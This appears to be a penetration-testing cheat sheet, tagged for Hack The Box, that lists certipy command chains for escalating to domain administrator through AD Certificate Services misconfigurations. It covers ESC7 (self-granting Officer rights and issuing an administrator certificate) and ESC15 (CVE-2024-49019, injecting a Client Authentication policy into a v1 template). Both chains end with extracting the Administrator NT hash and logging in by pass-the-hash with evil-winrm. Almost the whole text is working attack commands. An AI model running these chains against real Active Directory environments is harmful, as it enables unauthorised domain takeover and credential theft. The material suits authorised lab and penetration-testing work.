+++
title = "ADCS (certipy)"
date = 2026-11-26T12:00:00+00:00
draft = false
weight = 80
tags = ["cheatsheet", "reference"]
categories = ["HTB"]
summary = "Abusing AD Certificate Services with certipy — ESC7, ESC15."
ShowToc = true
+++

## ADCS (certipy) — ESC7 (ManageCA) chain

```bash
certipy find -u user@$DOMAIN -p pass -dc-ip $IP -vulnerable -stdout   # "no templates" line = noise; look for ESCx
# ESC7 = ManageCA right:
certipy ca  -ca <CA> -add-officer user -u user@$DOMAIN -p pass -dc-ip $IP      # 1. self-grant Officer (resets periodically!)
certipy req -ca <CA> -template SubCA -upn administrator@$DOMAIN -u user@$DOMAIN -p pass -dc-ip $IP   # 2. denied, note request ID
certipy ca  -ca <CA> -issue-request <id> -u user@$DOMAIN -p pass -dc-ip $IP    # 3. approve as Officer
certipy req -ca <CA> -retrieve <id> -u user@$DOMAIN -p pass -dc-ip $IP         # 4. -> administrator.pfx
certipy auth -pfx administrator.pfx -dc-ip $IP                                  # 5. PKINIT -> NT hash
# then pass-the-hash: evil-winrm -i $IP -u Administrator -H <hash>
```

### ESC15 — CVE-2024-49019 (v1 template, "enrollee supplies subject")
Schema-v1 template that doesn't pin app policies → inject a Client Authentication policy + set identity to Administrator.
```bash
faketime -f '+4h' certipy req -u user@$DOMAIN -p pass -dc-ip $IP -target dc01.$DOMAIN \
  -ca <CA> -template <v1Template> -upn administrator@$DOMAIN -application-policies 'Client Authentication'
#   -> administrator.pfx   (use faketime to beat clock skew on the auth step)
faketime -f '+4h' certipy auth -pfx administrator.pfx -dc-ip $IP        # PKINIT -> Administrator NT hash
evil-winrm -i $DOMAIN -u administrator -H <hash>
```
(`certipy find ... -vulnerable -stdout` flags `ESC15 : Enrollee supplies subject and schema version is 1.`)
